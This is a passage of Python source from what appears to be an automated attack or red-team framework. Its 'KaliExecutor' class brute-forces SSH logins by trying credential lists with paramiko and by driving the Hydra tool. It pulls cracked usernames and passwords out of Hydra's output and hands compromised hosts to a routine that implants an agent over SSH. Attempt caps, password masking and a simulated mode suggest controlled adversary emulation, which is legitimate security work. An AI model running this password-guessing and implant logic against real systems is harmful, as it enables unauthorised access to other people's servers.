        logger.debug(
            "SSH login to %s:%s, credentials to try: %s",
            host,
            port,
            masked_credentials,
        )
        tried = []
        for cred in credentials:
            if isinstance(cred, dict):
                username = cred.get("username")
                password = cred.get("password")
            elif isinstance(cred, (list, tuple)) and len(cred) == 2:
                username, password = cred
            else:
                continue
            if not username or not password:
                continue
            try:
                ssh = paramiko.SSHClient()
                ssh.set_missing_host_key_policy(paramiko.AutoAddPolicy())
                ssh.connect(host, port=port, username=username, password=password, timeout=5)
                return True, username, "SSH login successful", password, ssh
            except Exception as e:
                tried.append(f"{username}: {type(e).__name__} - {str(e)}")
                continue
        msg = "All credentials failed. Tried: [" + ", ".join(tried) + "]"
        return False, None, msg, None, None

    @staticmethod
    def _write_temp_list(items: list[str], suffix: str) -> str:
        temp_file = tempfile.NamedTemporaryFile(delete=False, mode="w", encoding="utf-8", suffix=f"_{suffix}.txt")
        try:
            temp_file.write("\n".join(items))
            temp_file.write("\n")
            return temp_file.name
        finally:
            temp_file.close()

    def _run_hydra(
        self,
        host: str,
        port: int,
        user_file: str,
        pass_file: str,
        total_attempts: int,
        threads: int = 1,
        rate_limit: int | None = None,
    ) -> tuple[bool, str | None, str | None, str, list[dict[str, object]], str]:
        command = [
            "hydra",
            "-L",
            user_file,
            "-P",
            pass_file,
            f"ssh://{host}",
            "-t",
            str(max(1, int(threads))),
            "-f",
            "-V",
        ]
        if rate_limit is not None and rate_limit > 0:
            # Hydra wait time between attempts (seconds).
            command.extend(["-W", str(rate_limit)])
        if port != 22:
            command.extend(["-s", str(port)])
        logger.debug("[BRUTEFORCE][HYDRA] command=%s", self._sanitize_hydra_command(command))
        try:
            result = subprocess.run(command, capture_output=True, text=True, timeout=300)
        except Exception as exc:
            return False, None, None, f"ERROR: hydra execution failed: {exc}", [], "connection_error"

        output = (result.stdout or "") + "\n" + (result.stderr or "")
        self._log_hydra_output_summary(result.stdout, result.stderr)
        attempts = self._log_hydra_attempts(output, total_attempts)
        failure_reason = self._summarize_hydra_failure(output)
        if failure_reason == "connection_error":
            for attempt in attempts:
                attempt["reason"] = "connection_error"
        success_line = None
        for line in output.splitlines():
            if "login:" in line and "password:" in line and ("ssh" in line or "host" in line):
                success_line = line
                break
        if success_line:
            match = re.search(r"login:\s*(\S+)\s+password:\s*(\S+)", success_line)
            if match:
                username = match.group(1)
                password = match.group(2)
                attempts = self._mark_attempt_success(attempts, username, password)
                return True, username, password, "Hydra credentials found.", attempts, "success"

        if result.returncode not in (0, 1):
            return (
                False,
                None,
                None,
                f"ERROR: hydra failed (code={result.returncode}): {output.strip()}",
                attempts,
                "connection_error",
            )

        return False, None, None, "Hydra finished with no valid credentials.", attempts, failure_reason

    def _implant_agent(self, state: AttackState, parameters: dict[str, Any]) -> dict[str, Any]:
        return self.agent_implanter.implant_via_ssh(state, parameters)

    @staticmethod
    def _cap_bruteforce_lists(
        usernames: list[str],
        passwords: list[str],
        max_attempts: int,
    ) -> tuple[list[str], list[str], bool]:
        if not usernames or not passwords:
            return usernames, passwords, False
        total_attempts = len(usernames) * len(passwords)
        if total_attempts <= max_attempts:
            return usernames, passwords, False
        max_passwords = max_attempts // max(1, len(usernames))
        if max_passwords == 0:
            return usernames[:max_attempts], passwords[:1], True
        return usernames, passwords[:max_passwords], True

    @staticmethod
    def _max_attempts_for_tier(tier: int) -> int:
        return 25 if tier == 1 else 50

    @staticmethod
    def _normalize_bruteforce_list(raw_items: object) -> list[str]:
        if raw_items is None:
            return []
        if isinstance(raw_items, str):
            return [raw_items]
        if isinstance(raw_items, list):
            return [str(item) for item in raw_items if item]
        return []

    @staticmethod
    def _log_hydra_output_summary(stdout: str | None, stderr: str | None) -> None:
        combined = (stdout or "") + "\n" + (stderr or "")
        lines = [line for line in combined.splitlines() if line.strip()]
        line_count = len(lines)
        logger.debug("[BRUTEFORCE][HYDRA] output_lines=%s", line_count)
        if not lines:
            return
        if line_count <= 10:
            for line in lines:
                logger.debug("[BRUTEFORCE][HYDRA] %s", KaliExecutor._mask_password_in_line(line))
            return
        for line in lines[:5]:
            logger.debug("[BRUTEFORCE][HYDRA] %s", KaliExecutor._mask_password_in_line(line))
        logger.debug("[BRUTEFORCE][HYDRA] ...")
        for line in lines[-5:]:
            logger.debug("[BRUTEFORCE][HYDRA] %s", KaliExecutor._mask_password_in_line(line))

    @staticmethod
    def _log_hydra_attempts(output: str, total_attempts: int) -> list[dict[str, object]]:
        patterns = [
            r"login:\s*(\S+)\s+password:\s*(\S+)",
            r"login\s+\"?(\S+)\"?\s+password\s+\"?(\S+)\"?",
        ]
        matches: list[tuple[str, str]] = []
        for pattern in patterns:
            matches = re.findall(pattern, output)
            if matches:
                break
        if not matches:
            logger.debug("[BRUTEFORCE][ATTEMPT] No per-attempt output captured")
            return []
        attempts: list[dict[str, object]] = []
        for idx, (username, password) in enumerate(matches, start=1):
            logger.debug(
                "[BRUTEFORCE] trying user=%s password=%s (%s/%s)",
                username,
                KaliExecutor._mask_secret(password),
                idx,
                total_attempts,
            )
            attempts.append(
                {
                    "username": username,
                    "password": password,
                    "success": False,
                    "reason": "auth_failed",
                }
            )
        return attempts

    @staticmethod
    def _mark_attempt_success(
        attempts: list[dict[str, object]],
        username: str,
        password: str,
    ) -> list[dict[str, object]]:
        for attempt in attempts:
            if attempt.get("username") == username and attempt.get("password") == password:
                attempt["success"] = True
                attempt["reason"] = "success"
                break
        return attempts

    @staticmethod
    def _summarize_hydra_failure(output: str) -> str:
        lowered = output.lower()
        if "connection" in lowered or "connect" in lowered or "timed out" in lowered:
            return "connection_error"
        if "no valid" in lowered or "no password" in lowered:
            return "auth_failed"
        return "auth_failed"

    @staticmethod
    def _build_result(
        action: ActionRecord,
        now: datetime,
        status: str,
        summary: str,
        observations: dict,
        attack_techniques: list[str]
    ) -> ExecutionResult:
        return ExecutionResult(
            execution_id=str(uuid4()),
            action_id=action.action_id,
            status=status,
            summary=summary,
            observations=observations,
            started_at=now,
            completed_at=KaliExecutor._utc_now(),
            metadata={
                "executor": KaliExecutor.executor_name,
                "simulated": status == "skipped",
                "attack_techniques": attack_techniques,
            },
        )

    @staticmethod
    def _simulated_result(action: ActionRecord, now: datetime, summary: str) -> ExecutionResult:
        return KaliExecutor._build_result(
            action, now, "skipped", summary,
            {"simulated": True, "requested_action": action.action_family},
            attack_techniques=[]
        )

    @staticmethod
    def _utc_now() -> datetime:
        return datetime.now(tz=timezone.utc)

    @staticmethod
    def _mask_secret(value: object) -> str:
        if value is None:
            return "***"
        text = str(value)
        return "***" if text else "***"

    @staticmethod
    def _mask_password_in_line(line: str) -> str:
        if not line:
            return line
        return re.sub(r"(password:\s*)(\S+)", r"\1***", line, flags=re.IGNORECASE)

    @staticmethod
    def _sanitize_hydra_command(command: list[str]) -> str:
        sanitized: list[str] = []
        for token in command:
            if token.endswith("_users.txt") or token.endswith("_passwords.txt"):
                sanitized.append("<temp>")
            elif os.path.exists(token):
                sanitized.append("<temp>")
            else:
                sanitized.append(token)
        return " ".join(sanitized)
